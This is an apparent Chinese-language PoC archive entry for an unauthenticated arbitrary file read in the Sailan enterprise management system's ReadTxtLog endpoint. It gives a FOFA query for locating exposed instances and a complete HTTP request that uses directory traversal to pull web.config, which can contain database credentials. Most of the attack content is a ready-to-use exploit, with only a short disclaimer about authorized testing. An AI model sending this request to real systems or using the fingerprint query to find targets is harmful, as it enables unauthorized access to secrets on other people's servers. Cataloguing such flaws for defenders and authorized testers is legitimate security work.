---
title: 赛蓝企业管理系统ReadTxtLog存在任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件读取
vendor: 赛蓝
product: 赛蓝企业管理系统
published: '2024-07-18'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7559.html
biupoc_url: https://poc.biu.life/ti/zYmz13SiFoJz06sGRu6212myMZ4oT-u5_NeI2DE_7Zt2eUa7XaJsc6K21usDJXqJmW8pf2UNP8sRK9VvbtJAMxz4vlwJAIzfCFFeINPVNj6NuZ1-iH5d_A3i1g
references:
- https://www.ddpoc.com/DVB-2024-7559.html
---

# 赛蓝企业管理系统ReadTxtLog存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zYmz13SiFoJz06sGRu6212myMZ4oT-u5_NeI2DE_7Zt2eUa7XaJsc6K21usDJXqJmW8pf2UNP8sRK9VvbtJAMxz4vlwJAIzfCFFeINPVNj6NuZ1-iH5d_A3i1g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：赛蓝企业管理系统
- **收录日期**：2024-07-18
- **PoC 状态**：Public

## 描述

赛蓝企业管理系统是一款为企业提供全面管理解决方案的软件系统,它能够帮助企业实现精细化管理,提高效率,降低成本。该赛蓝企业管理系统攻击者可通过该漏洞获取敏感信息。

## PoC

```http
# 赛蓝企业管理系统ReadTxtLog存在任意文件读取漏洞



赛蓝企业管理系统 ReadTxtLog 接口处存在任意文件读取漏洞，未经身份验证攻击者可通过该漏洞读取系统重要文件（如数据库配置文件、系统配置文件）、数据库配置文件等等，导致网站处于极度不安全状态。



## fofa



```java

body="www.cailsoft.com" || body="赛蓝企业管理系统"

```



## poc



```java

GET /BaseModule/SysLog/ReadTxtLog?FileName=../web.config HTTP/1.1

Host: 

Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2

Cookie: __RequestVerificationToken=EXiOGTuudShJEzYLR8AQgWCZbF2NB6_KXKrmqJJyp1cgyV6_LYy9yKQhNkHJGXXlbO_6NLQZPwUUdVZKH6e9KMuXyxV6Tg-w5Ftx-mKih3U1; ASP.NET_SessionId=2ofwed0gd2jc4paj0an0hpcl

Priority: u=0, i

User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:128.0) Gecko/20100101 Firefox/128.0

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/png,image/svg+xml,*/*;q=0.8

Accept-Encoding: gzip, deflate

Upgrade-Insecure-Requests: 1

```
```

独立文件：[`pocs/2024/2024_赛蓝企业管理系统readtxtlog存在任意文件读取漏洞.http`](../../pocs/2024/2024_赛蓝企业管理系统readtxtlog存在任意文件读取漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7559.html
